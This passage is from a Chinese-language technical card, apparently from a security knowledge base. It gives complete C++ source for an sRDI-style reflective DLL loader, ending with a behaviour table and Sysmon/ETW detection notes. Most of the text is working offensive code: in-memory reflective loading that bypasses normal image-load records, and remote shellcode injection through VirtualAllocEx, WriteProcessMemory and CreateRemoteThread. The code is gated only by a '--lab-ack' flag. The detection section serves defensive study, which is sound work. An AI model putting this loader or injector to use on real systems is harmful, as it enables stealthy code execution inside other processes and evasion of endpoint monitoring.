条件：见卡头前提；仅 x64 进程有效（`gs:[0x60]` 偏移为 x64 口径）；`PebLdrEntry` 字段偏移按 Windows 10/11 x64 核对，系统结构变化需重验；转发解析只处理 `MODULE.Func`，不处理 `#序号` 转发。
检测/噪声：只读本进程 PEB 链表与系统模块导出表，不写内存、不加载新模块、不触发文件 I/O 与网络；无独立系统遥测，检测面仅体现在后续 `load` 的调用栈与内存行为。

### 10. 本进程反射加载：复制、重定位、导入、TLS 与 DllMain

本段实现 `loadMode`：校验转换块头部与各段范围后，一次 `VirtualAlloc(..., PAGE_READWRITE)` 分配 `SizeOfImage` 私有页，复制镜像并应用 `DIR64` 重定位，逐项解析导入写入 IAT，调用 TLS 回调，按节 `Characteristics` 设置页保护并 `FlushInstructionCache`，再调用 `DllMain(DLL_PROCESS_ATTACH, nullptr)`；成功后可选调用零参数导出，随后 `DllMain(DLL_PROCESS_DETACH)`、`VirtualFree` 并逆序 `FreeLibrary`。异常路径释放映像区并卸载已加载依赖。

```cpp
// sRDI风格反射DLL加载器.cpp 第 10/12 段：本进程反射加载——复制、重定位、导入、TLS 与 DllMain
// sectionProtect：把节 Characteristics 的 EXECUTE/READ/WRITE 位映射为页保护常量；无权限返回 PAGE_NOACCESS。
DWORD sectionProtect(DWORD ch) {
    const bool ex = (ch & IMAGE_SCN_MEM_EXECUTE) != 0, rd = (ch & IMAGE_SCN_MEM_READ) != 0, wr = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (ex) return wr ? PAGE_EXECUTE_READWRITE : (rd ? PAGE_EXECUTE_READ : PAGE_EXECUTE);
    if (wr) return PAGE_READWRITE;
    return rd ? PAGE_READONLY : PAGE_NOACCESS;
}
// loadMode：读取转换块并在本进程反射加载；失败按 E_VERIFY/E_PERM/E_INTERNAL 抛出并释放资源，成功返回后内存已释放。
void loadMode(const Options& o, const ApiTable& api) {
    std::vector<uint8_t> blob = readWholeFile(toWide(o.shellcodePath), kMaxShellcodeBytes, "mapping blob");
    if (blob.size() < sizeof(BlobHeader)) throw CardError(3, "E_VERIFY", "blob smaller than header");
    BlobHeader h{};
    std::memcpy(&h, blob.data(), sizeof(h));
    // 头部校验：魔数/版本不符说明文件不是本卡 convert 产物；延迟导入标志在此阶段即拒绝。
    if (h.magic != kBlobMagic || h.version != kBlobVersion) throw CardError(3, "E_VERIFY", "blob magic/version mismatch; run convert first");
    if (h.flags & kFlagDelayImport) throw CardError(3, "E_VERIFY", "delay import table unsupported by this loader");
    // inBlob：检查段偏移与长度均落在块内且不覆盖头部，防损坏头部导致越界读。
    auto inBlob = [&](uint32_t off, uint64_t len) -> bool {
        return off >= sizeof(BlobHeader) && off <= blob.size() && len <= blob.size() - off;
    };
    if (h.imageSize == 0 || (h.imageSize % kSectionAlign) != 0 || !inBlob(sizeof(BlobHeader), h.imageSize)) throw CardError(3, "E_VERIFY", "blob image range invalid");
    if (!inBlob(h.relocOffset, static_cast<uint64_t>(h.relocCount) * sizeof(BlobReloc)) ||
        !inBlob(h.importOffset, static_cast<uint64_t>(h.importCount) * sizeof(BlobImport)) ||
        !inBlob(h.tlsOffset, static_cast<uint64_t>(h.tlsCount) * 4u) ||
        !inBlob(h.stringsOffset, h.stringsSize))
        throw CardError(3, "E_VERIFY", "blob sub-table range invalid");
    // strAt：按字符串池内偏移取 NUL 结尾 ANSI 串；先确认池内有结束符再返回指针。
    auto strAt = [&](uint32_t off) -> const char* {
        if (off >= h.stringsSize) throw CardError(3, "E_VERIFY", "string offset beyond pool");
        const uint8_t* poolBase = blob.data() + h.stringsOffset;
        for (uint32_t i = off; i < h.stringsSize; ++i) if (poolBase[i] == 0) return reinterpret_cast<const char*>(poolBase + off);
        throw CardError(3, "E_VERIFY", "unterminated string in pool");
    };
    emitLog("INFO", "load.begin", 0, "reflective loading mapping blob", std::string(), static_cast<long long>(blob.size()));
    // 1) 分配 RW 私有映像区：不尝试首选基址，delta 非零时由重定位修正；失败按访问拒绝归 E_PERM。
    auto* base = static_cast<uint8_t*>(api.virtualAlloc(nullptr, h.imageSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
    if (!base) {
        DWORD e = GetLastError();
        bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
        throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL", "VirtualAlloc failed: " + winErr(e));
    }
    std::vector<HMODULE> loaded;
    // cleanupModules：逆序 FreeLibrary 本函数加载的每个依赖句柄，清空列表防重复释放。
    auto cleanupModules = [&]() {
        for (auto it = loaded.rbegin(); it != loaded.rend(); ++it) if (api.freeLibrary) api.freeLibrary(*it);
        loaded.clear();
    };
    try {
        // 2) 复制转换块内的映射镜像（头 + 节）到新分配区。
        std::memcpy(base, blob.data() + sizeof(BlobHeader), h.imageSize);
        uint64_t delta = reinterpret_cast<uint64_t>(base) - h.preferredBase;
        emitLog("INFO", "mem.allocated", 0, "RW image allocated; relocated=" + std::to_string(delta != 0 ? 1 : 0), std::string(), static_cast<long long>(h.imageSize));
        // 3) 重定位：delta 为 0 跳过；否则逐个 DIR64 槽位把 64 位值加 delta。
        uint32_t applied = 0;
        if (delta != 0) {
            for (uint32_t i = 0; i < h.relocCount; ++i) {
                BlobReloc br{};
                std::memcpy(&br, blob.data() + h.relocOffset + static_cast<uint64_t>(i) * sizeof(BlobReloc), sizeof(br));
                if (static_cast<uint64_t>(br.rva) + 8u > h.imageSize) throw CardError(3, "E_VERIFY", "reloc slot beyond image");
                *reinterpret_cast<uint64_t*>(base + br.rva) += delta;
                ++applied;
            }
        }
        emitLog("INFO", "reloc.applied", 0, "DIR64 relocations applied: " + std::to_string(applied));
        // 4) 导入：LoadLibraryA 取模块、GetProcAddress 取函数（序号或名字）写入 IAT 槽；失败抛 E_VERIFY。
        for (uint32_t i = 0; i < h.importCount; ++i) {
            BlobImport bi{};
            std::memcpy(&bi, blob.data() + h.importOffset + static_cast<uint64_t>(i) * sizeof(BlobImport), sizeof(bi));
            if (static_cast<uint64_t>(bi.iatRva) + 8u > h.imageSize) throw CardError(3, "E_VERIFY", "IAT slot beyond image");
            const char* dllName = strAt(bi.dllNameOff);
            const char* fnName = strAt(bi.funcNameOff);
            HMODULE mod = api.loadLibraryA(dllName);
            if (!mod) throw CardError(3, "E_VERIFY", std::string("import module load failed: ") + dllName);
            loaded.push_back(mod);
            FARPROC proc = bi.ordinal ? api.getProcAddress(mod, MAKEINTRESOURCEA(bi.ordinal)) : api.getProcAddress(mod, fnName);
            if (!proc) throw CardError(3, "E_VERIFY", std::string("import function unresolved: ") + dllName + "!" + (bi.ordinal ? ("#" + std::to_string(bi.ordinal)) : fnName));
            *reinterpret_cast<uintptr_t*>(base + bi.iatRva) = reinterpret_cast<uintptr_t>(proc);
        }
        emitLog("INFO", "import.resolved", 0, "import slots resolved: " + std::to_string(h.importCount));
        // 5) TLS 回调：在改保护与 DllMain 之前按 DLL_PROCESS_ATTACH 逐个调用；RVA 必须落在映像内。
        for (uint32_t i = 0; i < h.tlsCount; ++i) {
            uint32_t r = 0;
            std::memcpy(&r, blob.data() + h.tlsOffset + static_cast<uint64_t>(i) * 4u, 4);
            if (r == 0 || static_cast<uint64_t>(r) + 1u > h.imageSize) throw CardError(3, "E_VERIFY", "TLS callback RVA beyond image");
            auto fn = reinterpret_cast<void (NTAPI*)(PVOID, DWORD, PVOID)>(base + r);
            fn(base, DLL_PROCESS_ATTACH, nullptr);
        }
        if (h.tlsCount) emitLog("INFO", "tls.called", 0, "TLS callbacks invoked: " + std::to_string(h.tlsCount));
        // 6) 分节改保护：从映射后的 e_lfanew 取节表（清头时 0x3C 槽仍保留），按 Characteristics 设页保护。
        uint32_t lfanew = 0;
        std::memcpy(&lfanew, base + 0x3Cu, sizeof(lfanew));
        if (lfanew < 0x40u || static_cast<uint64_t>(lfanew) + sizeof(IMAGE_NT_HEADERS64) > h.imageSize) throw CardError(3, "E_VERIFY", "mapped e_lfanew invalid");
        const auto* mnt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + lfanew);
        if (mnt->Signature != IMAGE_NT_SIGNATURE) throw CardError(3, "E_VERIFY", "mapped NT signature invalid");
        uint32_t nsec = mnt->FileHeader.NumberOfSections, secAlign = mnt->OptionalHeader.SectionAlignment;
        uint64_t secTbl = static_cast<uint64_t>(lfanew) + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + mnt->FileHeader.SizeOfOptionalHeader;
        if (nsec == 0 || nsec > kMaxSections || secAlign < kSectionAlign || (secAlign % kSectionAlign) != 0 ||
            secTbl + static_cast<uint64_t>(nsec) * sizeof(IMAGE_SECTION_HEADER) > h.imageSize)
            throw CardError(3, "E_VERIFY", "mapped section table invalid");
        for (uint32_t i = 0; i < nsec; ++i) {
            IMAGE_SECTION_HEADER s{};
            std::memcpy(&s, base + secTbl + static_cast<uint64_t>(i) * sizeof(IMAGE_SECTION_HEADER), sizeof(s));
            uint32_t span = alignUp(std::max(s.Misc.VirtualSize, s.SizeOfRawData), secAlign);
            if (span == 0) continue;
            if (static_cast<uint64_t>(s.VirtualAddress) + span > h.imageSize) throw CardError(3, "E_VERIFY", "mapped section exceeds image");
            DWORD oldProt = 0;
            if (!api.virtualProtect(base + s.VirtualAddress, span, sectionProtect(s.Characteristics), &oldProt)) {
                DWORD e = GetLastError();
                bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
                throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL", "VirtualProtect failed: " + winErr(e));
            }
        }
        api.flushInstructionCache(GetCurrentProcess(), base, h.imageSize);  // 改写代码页后刷新取指缓存
        emitLog("INFO", "protect.applied", 0, "section protections set and instruction cache flushed");
        // 7) DllMain(DLL_PROCESS_ATTACH, nullptr)：入口 RVA 为 0 的资源 DLL 跳过；返回 FALSE 不再调用 DETACH。
        using DllMainFn = BOOL (WINAPI*)(HINSTANCE, DWORD, LPVOID);
        DllMainFn dllMain = nullptr;
        if (h.entryRva != 0) {
            if (static_cast<uint64_t>(h.entryRva) + 1u > h.imageSize) throw CardError(3, "E_VERIFY", "entry RVA beyond image");
            dllMain = reinterpret_cast<DllMainFn>(base + h.entryRva);
            BOOL ok = dllMain(reinterpret_cast<HINSTANCE>(base), DLL_PROCESS_ATTACH, nullptr);
            emitLog("INFO", "dllmain.attach", ok ? 0 : 3, std::string("DllMain(DLL_PROCESS_ATTACH) returned ") + (ok ? "TRUE" : "FALSE"));
            if (!ok) throw CardError(3, "E_VERIFY", "DllMain(DLL_PROCESS_ATTACH) returned FALSE");
        }
        // 8) 可选导出调用：仅用于自备零参数测试导出；映射内解析不到名字时返回 E_NOT_FOUND。
        if (!o.callExport.empty()) {
            uintptr_t fn = resolveExportInModule(base, o.callExport.c_str());
            if (!fn) throw CardError(1, "E_NOT_FOUND", "export not found or forwarded in mapped image: " + o.callExport);
            using ExportFn = int (__cdecl*)();
            int rv = reinterpret_cast<ExportFn>(fn)();
            emitLog("INFO", "export.called", 0, "export called: name=" + o.callExport + " return=" + std::to_string(rv));
        }
        // 9) 正常清理：DllMain(DETACH) → VirtualFree → 逆序 FreeLibrary；全部完成记 cleanup.done。
        if (dllMain) dllMain(reinterpret_cast<HINSTANCE>(base), DLL_PROCESS_DETACH, nullptr);
        BOOL freed = VirtualFree(base, 0, MEM_RELEASE);
        base = nullptr;
        cleanupModules();
        if (!freed) throw CardError(2, "E_INTERNAL", "VirtualFree failed");
        emitLog("INFO", "cleanup.done", 0, "DllMain detach, VirtualFree and FreeLibrary completed");
    } catch (...) {
        // 异常路径：释放映像区并卸载已加载依赖；若异常发生在 DETACH 前，不重复调用 DLL 代码。
        if (base) VirtualFree(base, 0, MEM_RELEASE);
        cleanupModules();
        throw;
    }
}
```
条件：见卡头前提；`load` 必须传 `--lab-ack`；输入为 `convert` 产出的转换块，DLL 不得含延迟导入；`--call-export` 只用于自备无参数导出；本进程加载不涉及 `<TARGET_PID>`。
检测/噪声：`VirtualAlloc` 私有 RW 页、分节 `VirtualProtect`（`PAGE_EXECUTE_READ` 等）与 `FlushInstructionCache` 可见于 ETW-TI `NtAllocateVirtualMemory`/`NtProtectVirtualMemory` 与内存扫描（无模块加载对应的私有可执行页、无 `MZ` 时头被清零）；Sysmon 7 不出现该 DLL 的 `ImageLoaded`，`DllMain` 在宿主进程内执行；依赖模块经 `LoadLibraryA` 产生正常模块加载。

### 11. 远程注入：OpenProcess→VirtualAllocEx→WriteProcessMemory→VirtualProtectEx→CreateRemoteThread

本段实现 `injectMode`：校验 `--lab-ack` 与输入不是 PE/转换块后，按最小权限 `OpenProcess`，用 `IsWow64Process` 拒绝 32 位目标，依次 `VirtualAllocEx(PAGE_READWRITE)`、`WriteProcessMemory`、`VirtualProtectEx(PAGE_EXECUTE_READ)`、`CreateRemoteThread` 入口指向远程页起始、`WaitForSingleObject` 等待；仅在超时前退出后 `VirtualFreeEx`，超时不释放远程页，避免撤销执行中的代码。

```cpp
// sRDI风格反射DLL加载器.cpp 第 11/12 段：远程注入——打开目标、写入、改 RX、远程线程与等待
// injectMode：把位置无关 sRDI shellcode 注入同架构自有靶进程；失败按 D02 退出码抛出，句柄由守卫关闭。
void injectMode(const Options& o) {
    if (!o.labAck) throw CardError(1, "E_ARG", "--lab-ack is required for inject");
    uint64_t t0 = GetTickCount64();
    std::vector<uint8_t> sc = readWholeFile(toWide(o.shellcodePath), kMaxShellcodeBytes, "shellcode");
    // 输入形态校验：PE 文件（MZ）与本卡 convert 转换块（SRDI 魔数）都不是可执行 shellcode，直接拒绝。
    if (sc.size() >= 2 && sc[0] == 'M' && sc[1] == 'Z') throw CardError(3, "E_VERIFY", "input looks like a PE file, not shellcode");
    if (sc.size() >= 4) {
        uint32_t m = 0; std::memcpy(&m, sc.data(), 4);
        if (m == kBlobMagic) throw CardError(3, "E_VERIFY", "input is a convert mapping blob; inject expects position-independent sRDI shellcode");
    }
    // 1) 打开目标：只申请注入所需的三种权限，不请求 PROCESS_VM_READ 等额外权限。
    HANDLE hp = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, static_cast<DWORD>(o.targetPid));
    if (!hp) {
        DWORD e = GetLastError();
        if (e == ERROR_INVALID_PARAMETER) throw CardError(1, "E_NOT_FOUND", "target process not found");
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "OpenProcess failed: " + winErr(e));
    }
    // HandleGuard：作用域结束自动 CloseHandle，覆盖所有异常退出路径。
    struct HandleGuard { HANDLE h; ~HandleGuard() { if (h) CloseHandle(h); } } procGuard{hp};
    // 2) 位数检查：WOW64 目标为 32 位进程，x64 shellcode 位数不符即拒绝，避免目标崩溃。
    BOOL wow = FALSE;
    if (!IsWow64Process(hp, &wow)) throw CardError(3, "E_VERIFY", "IsWow64Process failed");
    if (wow) throw CardError(3, "E_VERIFY", "target is WOW64 (32-bit); x64 shellcode requires x64 target");
    emitLog("INFO", "process.opened", 0, "target opened for injection: pid=" + std::to_string(o.targetPid));
    const SIZE_T sz = sc.size();
    // 3) 远程分配 RW 私有页；访问拒绝归 E_PERM（受保护进程的常见结果）。
    LPVOID remote = VirtualAllocEx(hp, nullptr, sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) {
        DWORD e = GetLastError(); bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
        throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL", "VirtualAllocEx failed: " + winErr(e));
    }
    bool remoteLive = true, threadStarted = false;
    HANDLE ht = nullptr;
    // releaseRemote：只在远程线程尚未启动时释放，防止撤销仍在执行的代码页。
    auto releaseRemote = [&]() { if (remoteLive) { VirtualFreeEx(hp, remote, 0, MEM_RELEASE); remoteLive = false; } };
    try {
        // 4) 写入 shellcode 到远程 RW 页；写入字节数不足按失败处理。
        SIZE_T written = 0;
        if (!WriteProcessMemory(hp, remote, sc.data(), sz, &written) || written != sz) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "WriteProcessMemory failed: " + winErr(e));
        }
        emitLog("INFO", "mem.written", 0, "shellcode written into remote RW page", std::string(), static_cast<long long>(sz));
        // 5) 远程页保护 RW → RX，避免常驻 RWX 页。
        DWORD oldProt = 0;
        if (!VirtualProtectEx(hp, remote, sz, PAGE_EXECUTE_READ, &oldProt)) {
            DWORD e = GetLastError(); bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS);
            throw CardError(perm ? 4 : 2, perm ? "E_PERM" : "E_INTERNAL", "VirtualProtectEx failed: " + winErr(e));
        }
        emitLog("INFO", "mem.protected", 0, "remote page changed RW->RX");
        // 6) 创建远程线程：入口为远程页起始（sRDI 引导器在偏移 0 自定位），参数为空。
        ht = CreateRemoteThread(hp, nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(remote), nullptr, 0, nullptr);
        if (!ht) {
            DWORD e = GetLastError();
            throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2, e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL", "CreateRemoteThread failed: " + winErr(e));
        }
        threadStarted = true;
        emitLog("INFO", "thread.created", 0, "remote thread started at shellcode base");
        // 7) 等待线程退出：超时返回 E_TIMEOUT(2)，且不释放远程页（由 catch 保留内存）。
        DWORD wait = WaitForSingleObject(ht, o.timeoutMs);
        if (wait == WAIT_TIMEOUT) throw CardError(2, "E_TIMEOUT", "remote thread did not exit before timeout");
        if (wait != WAIT_OBJECT_0) throw CardError(2, "E_INTERNAL", "WaitForSingleObject failed");
        DWORD exitCode = 0;
        GetExitCodeThread(ht, &exitCode);  // 仅记录线程退出码，非 0 不改变加载器成功退出码
        emitLog("INFO", "thread.exited", 0, "remote thread exited; exit_code=" + std::to_string(exitCode));
        // 8) 线程已退出才释放远程页，避免执行中撤销内存；随后汇总注入结果。
        if (!VirtualFreeEx(hp, remote, 0, MEM_RELEASE)) throw CardError(2, "E_INTERNAL", "VirtualFreeEx failed");
        remoteLive = false;
        emitLog("INFO", "inject.ok", 0, "injection completed and remote page released", std::string(), static_cast<long long>(sz), static_cast<long long>(GetTickCount64() - t0));
    } catch (...) {
        if (ht) CloseHandle(ht);
        if (!threadStarted) releaseRemote();  // 线程未启动才可安全释放；已启动则保留到进程退出
        throw;
    }
    if (ht) CloseHandle(ht);
}
```
条件：见卡头前提；`inject` 必须传 `--lab-ack` 与 `--pid <TARGET_PID>`；目标须为 x64、非 PPL/受保护的自有隔离靶场进程；`<SHELLCODE_FILE>` 须为上游 sRDI 生成的位置无关 shellcode（不可用本卡转换块）。
检测/噪声：Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `PROCESS_VM_WRITE 0x20`/`PROCESS_VM_OPERATION 0x8`/`PROCESS_CREATE_THREAD 0x2`）、Sysmon 8（`CreateRemoteThread`，`StartAddress` 指向无模块归属的私有页）、Sysmon 7 缺该 DLL 的 `ImageLoaded`；远程页经 `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory` 变为 RW→RX 私有可执行页，线程起始地址落在该页；ATT&CK T1055、T1620。

### 12. 自检、主流程编排与异常收口

本段实现 `selftestMode`（验证 PEB 导出解析与合成节表的 `rvaToOffset` 公式；`<DLL_PATH>` 存在时做一次不写盘的转换试跑）、`run`（校验 x64 构建、解析参数、合并配置并按模式分派，`load` 要求 `--lab-ack`）与 `main`（分层捕获 `CardError`、`std::exception` 与未知异常，写 `fatal` 日志并返回 D02 退出码 0–4）。

```cpp
// sRDI风格反射DLL加载器.cpp 第 12/12 段：自检、主流程编排与异常收口
// selftestMode：只读自检；验证 PEB 能解析 kernel32 关键导出、rvaToOffset 公式与未命中返回 UINT32_MAX。
// <DLL_PATH> 存在时做完整解析与内存转换（不写 <SHELLCODE_FILE>、不分配可执行页、不调用 DLL 代码、不建线程）。
void selftestMode(const Options& o) {
    emitLog("INFO", "selftest.begin", 0, "selftest begin: no injection, no file writes");
    // 1) PEB 导出解析自检：任何关键指针为空都视为失败。
    ApiTable api = resolveApis();
    if (!api.loadLibraryA || !api.getProcAddress || !api.virtualAlloc || !api.virtualProtect || !api.flushInstructionCache)
        throw CardError(3, "E_VERIFY", "selftest: PEB export resolution incomplete");
    // 2) 合成节表校验 RVA→文件偏移公式：节内偏移、头部直通与未命中三种情况。
    PeInfo pe;
    pe.sizeOfHeaders = 0x400;
    IMAGE_SECTION_HEADER s{};
    s.VirtualAddress = 0x1000; s.Misc.VirtualSize = 0x200; s.SizeOfRawData = 0x200; s.PointerToRawData = 0x400;
    pe.sections.push_back(s);
    pe.raw.assign(0x600, 0);
    if (rvaToOffset(pe, 0x1000) != 0x400 || rvaToOffset(pe, 0x1004) != 0x404 || rvaToOffset(pe, 0x2FF) != 0x2FF || rvaToOffset(pe, 0x1300) != UINT32_MAX)
        throw CardError(3, "E_VERIFY", "selftest: rvaToOffset formula mismatch");
    // 3) 自备 DLL 存在时做一次内存转换试跑；文件缺失则跳过并输出 convert_dry_run=0。
    bool converted = false;
    DWORD attrs = GetFileAttributesW(toWide(o.dllPath).c_str());
    if (attrs != INVALID_FILE_ATTRIBUTES && !(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
        PeInfo d = parseHeaders(readWholeFile(toWide(o.dllPath), kMaxDllBytes, "DLL"));
        resolveExport(d, o.exportName);
        parseRelocs(d); parseImports(d); parseTlsAndDelay(d);
        std::vector<uint8_t> img = buildMappedImage(d, o.clearHeader);
        std::vector<uint8_t> blob = serializeBlob(d, std::move(img), o.clearHeader);
        // 只记录长度与计数，不落盘转换块。
        emitLog("INFO", "selftest.convert", 0,
                "dry-run convert ok: blob_bytes=" + std::to_string(blob.size()) + " relocs=" + std::to_string(d.relocRvas.size()) +
                " imports=" + std::to_string(d.imports.size()) + " tls=" + std::to_string(d.tlsRvas.size()), std::string(), static_cast<long long>(blob.size()));
        converted = true;
    }
    std::printf("selftest ok: peb_exports=1 rva_formula=1 convert_dry_run=%d\n", converted ? 1 : 0);
    emitLog("INFO", "selftest.ok", 0, "selftest passed");
}
// run：主流程；先拒绝 32 位构建，再解析命令行、合并配置并按模式分派，任何失败以 CardError 抛给 main。
int run(int argc, char** argv) {
#ifndef _WIN64
    throw CardError(3, "E_VERIFY", "x64 build required");
#endif
    Options o = parseArgs(argc, argv);
    std::string level = loadConfig(o);
    emitLog("INFO", "config.loaded", 0, "config loaded: log_level=" + level + " mode=" + o.mode);
    // 模式分派：selftest 与 convert 不需要 --lab-ack；load 解析 PEB 导出后进入反射加载；inject 内部检查确认标志。
    if (o.mode == "selftest") { selftestMode(o); return 0; }
    if (o.mode == "convert") { convertMode(o); return 0; }
    if (o.mode == "load") {
        if (!o.labAck) throw CardError(1, "E_ARG", "--lab-ack is required for load");
        ApiTable api = resolveApis();
        loadMode(o, api);
        return 0;
    }
    injectMode(o);
    return 0;
}
}  // namespace
// main：统一异常收口；CardError 原样透传 code/shortCode，标准异常与未知异常归 E_INTERNAL(2)，不暴露未知异常内容。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        // 受控错误：err 为 "短码: 详情"，rc 与进程退出码一致。
        emitLog("ERROR", "fatal", e.code, "aborted", std::string(e.shortCode) + ": " + e.detail);
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常按 E_INTERNAL(2) 兜底，保留 what() 便于排查。
        emitLog("ERROR", "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不输出内容，同样归 E_INTERNAL(2)。
        emitLog("ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`selftest` 不写文件、不注入、不映射 DLL；`load` 必须显式 `--lab-ack`；`main` 的 `fatal` 只含短码与详情，不含字节与地址。
检测/噪声：`selftest` 只读 PEB/系统导出表与可选本地 DLL 文件，无系统遥测；`load` 成功或失败的 `fatal` 日志为本程序自产记录，不是 EDR 遥测。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不读配置、不访问目标 | 0 | `E_OK` |
| `selftest` | 校验 PEB 导出解析与 RVA→文件偏移公式；`<DLL_PATH>` 存在时做内存转换试跑 | 0 | `E_OK`（`selftest.ok`） |
| `convert` 正常 | 读 `<DLL_PATH>`、校验 PE32+ AMD64、解析导出/重定位/导入/TLS、拼镜像并可选取清头、写 `<SHELLCODE_FILE>` | 0 | `E_OK`（`pe.verified`/`convert.ok`） |
| DLL 含 TLS 回调 | `convert` 收集回调 RVA 并记 `pe.tls`；`load` 在重定位后、改保护与 `DllMain` 前逐个以 `DLL_PROCESS_ATTACH` 调用 | 0（正常时） | `tls.called` |
| DLL 含延迟导入 | `convert` 记 `pe.delay_import` WARN 并写 `kFlagDelayImport`；`load` 在分配内存前以 `E_VERIFY` 拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 清头后依赖 `MZ` 的检索 | `convert --clear-header` 记 `pe.header_cleared` WARN；内存中无 `MZ`，按 `MZ` 定位映像的工具/钩子失败；可去掉该选项重转 | 0（转换成功） | `pe.header_cleared` |
| 导出找不到 / 导出为转发项 | `convert --export` 名称未命中返回 `E_NOT_FOUND`；`load --call-export` 未命中返回 `E_NOT_FOUND`；转发入口返回 `E_VERIFY` | 1 或 3 | `E_NOT_FOUND` / `E_VERIFY` |
| 非 AMD64 DLL、`Machine` 或 `Magic` 不符、节/目录越界、不支持的 `DIR64` 以外的重定位 | `parseHeaders`/`parseRelocs`/`parseImports`/`parseTlsAndDelay` 在分配或写出前拒绝 | 3 | `E_VERIFY` |
| `load` 正常 | `VirtualAlloc(RW)` → 复制 → 重定位 → 导入 → TLS → 分节保护+刷缓存 → `DllMain(ATTACH)` → 可选导出 → `DllMain(DETACH)` → `VirtualFree` → 逆序 `FreeLibrary` | 0 | `E_OK`（`protect.applied`/`dllmain.attach`/`cleanup.done`） |
| `DllMain` 返回 `FALSE` 或导入模块/函数解析失败 | `load` 不调用 `DLL_PROCESS_DETACH`，释放映像并卸载已加载依赖后退出 | 3 | `E_VERIFY` |
| 注入正常 | `OpenProcess` → `VirtualAllocEx(RW)` → `WriteProcessMemory` → `VirtualProtectEx(RX)` → `CreateRemoteThread` → 等待退出 → `VirtualFreeEx` | 0 | `E_OK`（`thread.exited`/`inject.ok`） |
| 目标为 32 位（WOW64）或输入为 PE/转换块 | 在 `VirtualAllocEx` 之前拒绝，不改目标内存 | 3 | `E_VERIFY` |
| 目标 PID 不存在 / 受保护进程拒绝访问 | 不存在归 `E_NOT_FOUND`；`ERROR_ACCESS_DENIED` 归 `E_PERM`，不重试 | 1 或 4 | `E_NOT_FOUND` / `E_PERM` |
| 远程线程等待超时 | 记 `E_TIMEOUT`，关闭线程句柄，**不释放**仍可能执行的远程页，不调用 `TerminateThread` | 2 | `E_TIMEOUT` |
| 配置 JSON 错误、类型不符、路径/枚举/PID 非法 | 配置层在分派前拒绝，不触碰目标 | 3 或 1 | `E_JSON` / `E_VERIFY` / `E_ARG` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 与 [反射式DLL加载（R-C2X-28）](../../../../检测响应/免杀与终端规避/代码卡/注入/反射式DLL加载.md) 整理；本卡只做文档核对，未在实机采集事件，事件号与字段名以目标 Windows 版本 manifest 为准，具体规则名与阈值**写卡时回填**。

- **Sysmon 7 缺失对应 DLL 加载**：反射加载不经过 `LdrLoadDll`/映像节映射，目标进程 `PEB` 的 `Ldr` 链表没有该 DLL，内核映像加载通知不触发，因此 Sysmon 事件 ID 7（`ImageLoad`：`ImageLoaded`、`Signed`、`Hash`）中**没有 `<DLL_PATH>` 对应记录**；`load` 与 sRDI 注入皆如此。若某进程突然出现 `DllMain` 效果、导出行为或线程执行，而 7 号事件历史里没有对应 DLL，是「无文件模块」线索；依赖 DLL 若经 `LoadLibraryA` 新加载会有正常 7 号事件，不能把「有依赖模块加载」误判为被加载 DLL 本身。
- **Sysmon 10 与 8（远程注入动作）**：`inject` 的 `OpenProcess`（`PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE`）产生 Sysmon 10（`ProcessAccess`：`SourceImage`、`TargetImage`、`GrantedAccess`，其中含 `0x8`、`0x20`、`0x2` 位，常见组合按版本显示为 `0x1FFFFF` 等）；`CreateRemoteThread` 产生 Sysmon 8（`CreateRemoteThread`：`SourceImage`、`TargetImage`、`StartAddress`、`StartModule`）。关键判读：`StartModule` 为空或 `StartAddress` 不在任何已加载模块地址区间内，而落在刚分配的私有可执行页；同一 `TargetProcessGuid` 短时间内先有 10（含写/执行权限）再有 8，是远程映射/注入的强关联。本进程 `load` 不产生 8/10。
